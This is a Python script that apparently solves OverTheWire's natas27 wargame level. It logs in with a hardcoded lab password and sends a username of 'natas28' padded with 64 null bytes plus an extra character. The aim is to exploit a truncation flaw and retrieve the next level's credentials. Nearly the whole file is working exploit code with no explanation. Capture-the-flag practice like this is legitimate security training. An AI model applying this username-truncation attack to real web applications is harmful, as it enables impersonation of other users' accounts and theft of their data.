import requests

def fetch(username, password):
    response = requests.get(
        f'http://natas27.natas.labs.overthewire.org/',
        auth=('natas27', 'u3RRffXjysjgwFU6b9xa23i6prmUsYne'),
        params={
            'username': username,
            'password': password,
        },
    )
    return response.content.decode()


password = 'a'
user = 'natas28'
user1 = requests.utils.quote(user + ('\0' * 64) + 'b')
response = fetch(user1, password)
print(response)

response = fetch(user, password)
print(response)
